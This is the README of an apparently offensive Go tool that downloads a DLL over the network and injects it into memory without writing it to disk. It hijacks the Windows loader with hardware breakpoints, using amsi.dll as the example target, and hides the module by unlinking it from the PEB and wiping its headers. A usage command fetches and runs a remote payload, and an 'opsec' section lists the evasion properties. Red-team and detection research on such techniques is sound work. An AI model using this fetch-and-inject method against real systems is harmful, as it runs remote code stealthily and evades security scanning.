# hwbp

fileless dll injection via hardware breakpoints in go

## overview

this tool performs dll injection without ever writing the payload to disk. it uses hardware breakpoints to intercept the windows loader and redirect it to load a manually mapped pe from memory.

## how it works

1. **download payload** - dll bytes are fetched over the network (never touches disk)
2. **manual pe mapping** - the payload is parsed and mapped into memory:
   - sections copied to allocated memory
   - relocations applied
   - imports resolved
3. **hwbp interception** - hardware breakpoints are set on:
   - `ntopensection` - returns a dummy section handle instead of opening the real dll
   - `ntmapviewofsection` - returns our pre-mapped pe base address instead of mapping from disk
4. **loader hijack** - `loadlibraryw` is called for the target dll (e.g. `amsi.dll`), but the loader receives our payload instead
5. **cleanup** - module is unlinked from peb and pe headers are wiped

## requirements

**this requires a patched go compiler with hardware breakpoint support.** the standard go runtime does not expose hwbp functionality.

patched go source: https://github.com/carved4/go-hwbp

## usage

```
hwbp.exe -url <payload_url> -target <dll_to_hijack> [-call <export>] [-peb]
```

### flags

- `-url` - url to download dll payload from (required)
- `-target` - dll name to hijack, e.g. `amsi.dll` (required)
- `-call` - optional export function to call after injection
- `-peb` - dump loaded modules after injection

### example

```bash
./hwbp.exe -url "https://github.com/carterjones/hello-world-dll/releases/download/v1.0.0/hello-world-x64.dll" -target amsi.dll -call MessageBoxThread
```

output:
```
    ╦ ╦╦ ╦╔╗ ╔═╗
    ╠═╣║║║╠╩╗╠═╝
    ╩ ╩╚╩╝╚═╝╩  
    fileless dll injection via hwbp
    github.com/carved4

[+] target dll: amsi.dll
[+] payload url: https://github.com/carterjones/hello-world-dll/releases/download/v1.0.0/hello-world-x64.dll

[*] downloading payload bytes...
[+] downloaded 10752 bytes

[+] target dll: amsi.dll
[+] payload size: 10752 bytes
[*] manually mapping payload pe...
[+] pe loaded at base: 0x14e690d0000
[+] payload mapped at: 0x14e690d0000 (size: 0x8000)
[*] creating dummy section handle...
[+] dummy section handle: 0x474
[+] hwbp set on ntopensection (slot 0)
[+] hwbp set on ntmapviewofsection (slot 1)
[*] triggering loadlibrary for amsi.dll...
[+] loader mapped at: 0x14e690d0000
[+] payload base: 0x14e690d0000
[+] injection successful!

[*] calling export: MessageBoxThread
[+] payload base: 0x14e690d0000
[+] MessageBoxThread address: 0x14e690d1000
[*] calling MessageBoxThread()...
[+] function returned: 0
```

## opsec

- payload never written to disk
- module unlinked from peb (not visible in module enumeration)
- pe headers wiped (no mz/pe signature at base address)
- target dll appears loaded but contains injected code

## dependencies

- [go-wincall](https://github.com/carved4/go-wincall) - windows api calls and indirect syscalls

## credits

github.com/carved4
